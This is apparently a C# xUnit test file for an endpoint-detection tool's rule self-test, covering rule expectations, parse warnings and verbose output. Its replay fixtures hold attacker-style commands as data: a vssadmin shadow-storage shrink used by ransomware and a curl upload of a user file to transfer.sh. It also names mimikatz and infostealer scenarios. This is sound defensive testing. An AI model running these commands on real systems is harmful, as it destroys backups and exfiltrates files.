using System.Text.RegularExpressions;
using BruceEDR.Core;
using BruceEDR.Detection;
using BruceEDR.Hosting;
using BruceEDR.Replay;
using Xunit;

namespace BruceEDR.Tests;

/// <summary>
/// The rule-author loop. Writing a first rule from the documents passed <c>--selftest</c> without the rule ever being
/// tested: two shipped rules had already put the process over the line, so every expectation held with or without it,
/// and nothing printed which rules fired. A scenario with a single backslash in a path failed as "0 signals" with no
/// line number. These pin the three fixes: <c>rule:&lt;id&gt;</c>, printed parse warnings, and <c>--verbose</c>.
/// </summary>
[Collection(ReplayAloneCollection.Name)]
public sealed class SelfTestFeedbackTests : IDisposable
{
    private readonly string _root = Path.Combine(Path.GetTempPath(), "bruce-selftest-" + Guid.NewGuid().ToString("N"));

    public void Dispose()
    {
        try { Directory.Delete(_root, recursive: true); } catch { }
    }

    // A rule no shipped rule covers (the shipped packs score deleting shadow copies, not shrinking their storage), and a
    // trace that contains it.
    private const string ShadowRule = """
        {
          "name": "Test pack",
          "rules": [{
            "id": "shadow-storage-shrunk",
            "title": "Shadow copy storage resized from the command line",
            "description": "Ransomware shrinks the shadow copy storage so that Windows deletes the copies and files cannot be restored.",
            "score": 45,
            "techniques": ["T1490"],
            "kinds": ["ProcessStart"],
            "detection": [{ "all": [
              { "field": "processName", "op": "in", "values": ["vssadmin.exe"] },
              { "field": "commandLine", "op": "regex", "value": "(?i)resize\\s+shadowstorage" }
            ] }],
            "falsePositives": ["A backup job."]
          }]
        }
        """;

    private static string Scenario(params string[] expect) =>
        "{\"meta\":{\"name\":\"shadow\",\"start\":\"2026-06-01T10:00:00Z\",\"expect\":[" + string.Join(",", expect.Select(e => "\"" + e + "\"")) + "]}}\n" +
        "{\"at\":0,\"kind\":\"ProcessStart\",\"pid\":1044,\"parentPid\":1004,\"processName\":\"explorer.exe\",\"imagePath\":\"C:\\\\Windows\\\\explorer.exe\",\"commandLine\":\"C:\\\\Windows\\\\explorer.exe\"}\n" +
        "{\"at\":1000,\"kind\":\"ProcessStart\",\"pid\":4000,\"parentPid\":1044,\"processName\":\"cmd.exe\",\"imagePath\":\"C:\\\\Windows\\\\System32\\\\cmd.exe\",\"commandLine\":\"cmd.exe\"}\n" +
        "{\"at\":2500,\"kind\":\"ProcessStart\",\"pid\":4300,\"parentPid\":4000,\"processName\":\"vssadmin.exe\",\"imagePath\":\"C:\\\\Windows\\\\System32\\\\vssadmin.exe\",\"commandLine\":\"vssadmin.exe resize shadowstorage /for=C: /on=C: /maxsize=401MB\"}\n";

    /// <summary>A scratch rules folder holding the shipped packs plus, optionally, the rule under test, and a scenarios folder.</summary>
    private (string Rules, string Scenarios) Scratch(bool withMyRule, string scenarioText, string scenarioFile = "shadow.jsonl")
    {
        string rules = Path.Combine(_root, "rules"), scenarios = Path.Combine(_root, "scenarios");
        Directory.CreateDirectory(rules);
        Directory.CreateDirectory(scenarios);
        foreach (var f in Directory.GetFiles(TeachingFixtures.RepoFile("rules", "detection"), "*.json"))
            File.Copy(f, Path.Combine(rules, Path.GetFileName(f)), overwrite: true);
        if (withMyRule) File.WriteAllText(Path.Combine(rules, "90-mine.json"), ShadowRule);
        File.WriteAllText(Path.Combine(scenarios, scenarioFile), scenarioText);
        return (rules, scenarios);
    }

    private static (int Exit, string Output) RunSelfTest(string rules, string scenarios, bool verbose = false)
    {
        var w = new StringWriter();
        int exit = SelfTest.Run(rules, scenarios, w, allowEmpty: false, verbose: verbose);
        return (exit, w.ToString());
    }

    // --------------------------------------------------------------- rule:<id>

    [Fact]
    public void A_Rule_Expectation_Passes_Only_When_That_Rule_Is_The_One_That_Scored()
    {
        const string expect = "rule:shadow-storage-shrunk:pid=4300";

        var withRule = Scratch(withMyRule: true, Scenario(expect, "warn:pid=4300", "technique:T1490"));
        var (exit, output) = RunSelfTest(withRule.Rules, withRule.Scenarios);
        Assert.True(exit == 0, output);
        Assert.Contains("shadow.jsonl", output);
        Assert.Contains("PASS", output);

        // The same scenario without the rule: warn: and technique: cannot hold either here, so use only rule: to prove
        // that it is the expectation that notices the rule is missing.
        Directory.Delete(_root, recursive: true);
        var withoutRule = Scratch(withMyRule: false, Scenario(expect));
        (exit, output) = RunSelfTest(withoutRule.Rules, withoutRule.Scenarios);
        Assert.NotEqual(0, exit);
        Assert.Contains("unmet: rule:shadow-storage-shrunk:pid=4300 -- rule 'shadow-storage-shrunk' scored nothing for pid 4300", output);
    }

    [Fact]
    public void Without_A_Rule_Expectation_The_Scenario_Passes_Whether_Or_Not_The_Rule_Exists()
    {
        // The failure this feature exists for, reproduced: shipped rules already score a curl upload to a paste service,
        // so verdict and score expectations hold with none of the author's own rules loaded.
        const string curl = "{\"meta\":{\"name\":\"curl\",\"start\":\"2026-06-01T10:00:00Z\",\"expect\":[\"warn:pid=4242\",\"score>=40:pid=4242\",\"technique:T1567\"]}}\n" +
            "{\"at\":0,\"kind\":\"ProcessStart\",\"pid\":4000,\"parentPid\":1044,\"processName\":\"cmd.exe\",\"imagePath\":\"C:\\\\Windows\\\\System32\\\\cmd.exe\",\"commandLine\":\"cmd.exe\"}\n" +
            "{\"at\":1000,\"kind\":\"ProcessStart\",\"pid\":4242,\"parentPid\":4000,\"processName\":\"curl.exe\",\"imagePath\":\"C:\\\\Windows\\\\System32\\\\curl.exe\",\"commandLine\":\"curl.exe -F file=@C:\\\\Users\\\\a\\\\notes.txt https://transfer.sh/\"}\n";
        var s = Scratch(withMyRule: false, curl, "curl.jsonl");

        var (exit, output) = RunSelfTest(s.Rules, s.Scenarios, verbose: true);

        Assert.True(exit == 0, output);
        // And --verbose shows which shipped rules did the work, so the author can see their rule would have added nothing new.
        Assert.Contains("anonymous-file-drop-service", output);
    }

    [Fact]
    public void A_No_Rule_Expectation_Holds_For_A_Benign_Trace_And_Fails_When_The_Rule_Fires()
    {
        var s = Scratch(withMyRule: true, Scenario("no-rule:shadow-storage-shrunk"));
        var (exit, output) = RunSelfTest(s.Rules, s.Scenarios);

        Assert.NotEqual(0, exit);
        Assert.Contains("rule 'shadow-storage-shrunk' DID score for any process", output);
        Assert.Contains("vssadmin.exe resize shadowstorage /for=C: /on=C: /maxsize=401MB", output);
    }

    [Fact]
    public void A_Rule_Expectation_Against_An_Engine_That_Cannot_Say_Fails_Instead_Of_Passing()
    {
        var engine = new SilentEngine();
        var scenario = TraceFormat.Parse(new[]
        {
            "{\"meta\":{\"name\":\"x\",\"expect\":[\"rule:anything\"]}}",
            "{\"at\":0,\"kind\":\"ProcessStart\",\"pid\":1,\"processName\":\"a.exe\"}"
        }, "x", out _);

        var result = new TraceReplay(_ => engine).Run(scenario);

        Assert.False(result.Success);
        Assert.Null(result.Findings);
        Assert.Contains("does not report which rules scored", result.UnmetExpectations.Single());
    }

    private sealed class SilentEngine : IReplayEngine
    {
        public IReadOnlyList<ReplayVerdict> Feed(Signal signal) => Array.Empty<ReplayVerdict>();
        public IReadOnlyDictionary<int, int> Scores() => new Dictionary<int, int>();
    }

    [Theory]
    [InlineData("rule:my-rule")]
    [InlineData("rule:my-rule:pid=4242")]
    [InlineData("RULE:My-Rule:PID=7")]
    [InlineData("no-rule:my-rule")]
    [InlineData("no-rule:my-rule:pid=4242")]
    [InlineData("rule:watchlist:name:mimikatz")]
    [InlineData("rule:watchlist:name:mimikatz:pid=12")]
    public void The_Rule_Grammar_Accepts_An_Id_With_An_Optional_Pid(string expectation)
        => Assert.True(Expectation.IsWellFormed(expectation, out string err), err);

    [Theory]
    [InlineData("rule:")]
    [InlineData("rule")]
    [InlineData("rule:two words")]
    [InlineData("rule:my-rule:pid=")]
    [InlineData("rule:my-rule:pid=abc")]
    [InlineData("no-rule:")]
    [InlineData("rule::pid=3")]
    public void The_Rule_Grammar_Refuses_What_It_Cannot_Check(string expectation)
        => Assert.False(Expectation.IsWellFormed(expectation, out _));

    [Fact]
    public void The_Failure_Message_Names_The_Rules_That_Did_Fire()
    {
        var findings = new[]
        {
            new ReplayFinding(4242, "curl.exe", "paste-service-contact", 40, "t"),
            new ReplayFinding(4242, "curl.exe", "http-post-file-upload-from-lolbin", 50, "t"),
            new ReplayFinding(7, "other.exe", "run-key-write", 25, "t"),
        };

        string? msg = Expectation.Check("rule:mine:pid=4242", Array.Empty<ReplayVerdict>(), new Dictionary<int, int>(), findings);

        Assert.NotNull(msg);
        Assert.Contains("http-post-file-upload-from-lolbin, paste-service-contact", msg);
        Assert.DoesNotContain("run-key-write", msg);   // another pid
        Assert.Null(Expectation.Check("rule:paste-service-contact", Array.Empty<ReplayVerdict>(), new Dictionary<int, int>(), findings));
        Assert.Null(Expectation.Check("rule:PASTE-SERVICE-CONTACT:pid=4242", Array.Empty<ReplayVerdict>(), new Dictionary<int, int>(), findings));
        Assert.NotNull(Expectation.Check("rule:paste-service-contact:pid=7", Array.Empty<ReplayVerdict>(), new Dictionary<int, int>(), findings));
    }

    // ----------------------------------------------------------- parse warnings

    [Fact]
    public void A_Single_Backslash_In_A_Path_Prints_The_Line_And_Fails_Instead_Of_Reading_Zero_Signals_In_Silence()
    {
        // The natural mistake on Windows: one backslash where JSON needs two.
        string bad = "{\"meta\":{\"name\":\"bad\",\"expect\":[\"warn:pid=4242\"]}}\n" +
                     "{\"at\":0,\"kind\":\"ProcessStart\",\"pid\":4242,\"processName\":\"curl.exe\",\"imagePath\":\"C:\\Windows\\System32\\curl.exe\"}\n";
        var s = Scratch(withMyRule: false, bad, "bad.jsonl");

        var (exit, output) = RunSelfTest(s.Rules, s.Scenarios);

        Assert.NotEqual(0, exit);
        Assert.Contains("bad.jsonl", output);
        Assert.Contains("FAIL (0 signals", output);
        Assert.Contains("warning: line 2", output);
        Assert.Contains("no signal was read from this file", output);
        Assert.Contains("must be doubled", output);
    }

    [Fact]
    public void Verbose_Does_Not_Print_A_Summary_For_A_File_That_Read_No_Signal()
    {
        // The summary of an empty replay can say RESULT: PASS (nothing was expected) beside a FAIL line.
        string bad = "{\"meta\":{\"name\":\"bad\",\"expect\":[\"verdicts<=3\"]}}\n" +
                     "{\"at\":0,\"kind\":\"ProcessStart\",\"pid\":4242,\"processName\":\"curl.exe\",\"imagePath\":\"C:\\Windows\\curl.exe\"}\n";
        var s = Scratch(withMyRule: false, bad, "bad.jsonl");

        var (exit, output) = RunSelfTest(s.Rules, s.Scenarios, verbose: true);

        Assert.NotEqual(0, exit);
        Assert.Contains("FAIL (0 signals", output);
        Assert.Contains("warning: line 2", output);
        Assert.DoesNotContain("| Replay: bad", output);
        Assert.DoesNotContain("RESULT: PASS", output);
    }

    [Fact]
    public void A_Partial_Xml_Recording_Fails_The_File_And_Verbose_Summary()
    {
        var valid = SysmonFixture.Start(0, 500, 400, @"C:\Tools\a.exe", "a.exe", 1);
        var s = Scratch(false, "<Events>" + valid + "<Event>", "partial.xml");
        var (exit, output) = RunSelfTest(s.Rules, s.Scenarios, verbose: true);
        Assert.NotEqual(0, exit);
        Assert.Contains("FAIL (1 signals", output);
        Assert.Contains("RESULT: FAIL", output);
        Assert.DoesNotContain("RESULT: PASS", output);

        File.WriteAllText(Path.Combine(s.Scenarios, "partial.xml"), "<Events>");
        var empty = RunSelfTest(s.Rules, s.Scenarios);
        Assert.NotEqual(0, empty.Exit);
        Assert.DoesNotContain("backslash", empty.Output);
    }

    [Fact]
    public void A_Warning_Is_Printed_Even_When_The_Scenario_Still_Passes()
    {
        string text = "{\"meta\":{\"name\":\"w\",\"expect\":[\"verdicts<=5\"]}}\n" +
                      "{\"at\":0,\"kind\":\"ProcessStart\",\"pid\":1,\"processName\":\"a.exe\",\"colour\":\"blue\"}\n";
        var s = Scratch(withMyRule: false, text, "w.jsonl");

        var (exit, output) = RunSelfTest(s.Rules, s.Scenarios);

        // The warning is printed, and a scenario with a line the parser dropped fails the self-test: it asserts less
        // than its author thinks, so "passing" it would say more than was checked.
        Assert.NotEqual(0, exit);
        Assert.Contains("w.jsonl", output);
        Assert.Contains("warning:", output);
        Assert.Contains("colour", output);
        Assert.Single(Regex.Matches(output, "unknown field 'colour'"));   // once, not once per printer
    }

    [Fact]
    public void The_Shipped_Scenarios_Run_With_No_Warning_And_No_Verbose_Noise_By_Default()
    {
        var (exit, output) = RunSelfTest(TeachingFixtures.RepoFile("rules", "detection"), TeachingFixtures.RepoFile("Replay", "scenarios"));

        Assert.True(exit == 0, output);
        Assert.DoesNotContain("warning:", output);
        Assert.DoesNotContain("reasons, by process", output);
        foreach (var name in new[] { "benign-developer-day", "infostealer-chain", "melted-dropper", "rat-beacon" })
            Assert.Contains(name + ".jsonl", output);
    }

    // ------------------------------------------------------------------ verbose

    [Fact]
    public void Verbose_Prints_Every_Reason_With_Its_Points_And_The_Rule_That_Scored_It()
    {
        var (exit, output) = RunSelfTest(TeachingFixtures.RepoFile("rules", "detection"), TeachingFixtures.RepoFile("Replay", "scenarios"), verbose: true);

        Assert.True(exit == 0, output);
        Assert.Contains("reasons, by process", output);
        Assert.Contains("pid 4816 powershell.exe", output);
        // One observation is scored once: a builtin heuristic and a pack rule that describe the same thing (an Office
        // program starting a script host) do not both add points, so only the rule's row, which carries the evidence, shows.
        Assert.Contains("lolbin-office-parent", output);
        Assert.DoesNotContain("builtin-unusual-parent", output);
        Assert.Contains("+45", output);
        // The replay summary is there too (what fired and when).
        Assert.Contains("verdicts", output);
        // A scenario in which nothing scores says so rather than printing an empty list.
        Assert.Contains("benign-developer-day.jsonl", output);
    }

    [Fact]
    public void Findings_Cover_A_Process_That_Scored_But_Never_Reached_A_Verdict()
    {
        // Verdicts alone would hide a rule that fired below the warn score: exactly the rule a first-rule author wants to see.
        var tiny = new DetectionRule
        {
            Id = "tiny-rule", Title = "tiny", Score = 10, Kinds = new[] { "ProcessStart" },
            Detection = new[]
            {
                new RuleClause { All = new[] { new RuleCondition { Field = "processName", Op = MatchOp.Equals, Value = "tiny.exe" } } }
            },
            FalsePositives = new[] { "none" },
        };
        var scenario = TraceFormat.Parse(new[]
        {
            "{\"at\":0,\"kind\":\"ProcessStart\",\"pid\":77,\"parentPid\":1,\"processName\":\"tiny.exe\",\"imagePath\":\"C:\\\\x\\\\tiny.exe\",\"commandLine\":\"tiny.exe\"}"
        }, "tiny", out _);
        var run = TeachingFixtures.Replay(scenario, RuleSet.Of(tiny));

        Assert.Empty(run.Verdicts);
        Assert.Equal(10, run.Engine.AllScores()[77]);

        var findings = SelfTest.FindingsOf(run.Engine);

        var f = Assert.Single(findings);
        Assert.Equal(("tiny-rule", 77, 10), (f.RuleId, f.Pid, f.Points));
        Assert.Equal("tiny.exe", f.ProcessName);
    }
}
